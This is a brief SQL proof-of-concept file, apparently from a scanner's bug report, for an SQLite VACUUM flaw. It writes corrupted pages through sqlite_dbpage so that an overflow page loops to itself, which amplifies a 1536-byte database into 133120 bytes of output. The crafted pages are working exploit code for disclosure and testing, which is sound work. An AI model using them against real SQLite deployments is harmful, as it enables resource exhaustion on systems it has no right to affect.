-- OSS-Scanner bug 46 (fix bc35c61923, 2026-12-20): sqlite3BtreeTransferRow follows an
-- overflow-page loop for the claimed payload size during VACUUM.
-- Build with a dbpage-enabled shell (.dbconfig defensive off):
--   sqlite3_353_pg cov.db < pocs/07_transferrow_amplification.sql
--   sqlite3_353_pg "file:cov.db?mode=ro" "VACUUM main INTO 'covout.db';"
-- Result on 3.53.0: rc=0, ASan clean; output 133120 bytes from a 1536-byte input
--   (500-byte row with a payload claiming 131072 bytes and overflow page 3 -> itself).
.dbconfig defensive off
PRAGMA page_size=512;
CREATE TABLE t(a);
INSERT INTO t(rowid,a) VALUES(1,zeroblob(500));
UPDATE sqlite_dbpage SET data=unhex('0D0000000101D10001D1'
  || hex(zeroblob(455)) || '8880000104908004'
  || hex(zeroblob(35)) || '00000003') WHERE pgno=2;
UPDATE sqlite_dbpage SET data=unhex('00000003' || hex(zeroblob(508)))
 WHERE pgno=3;
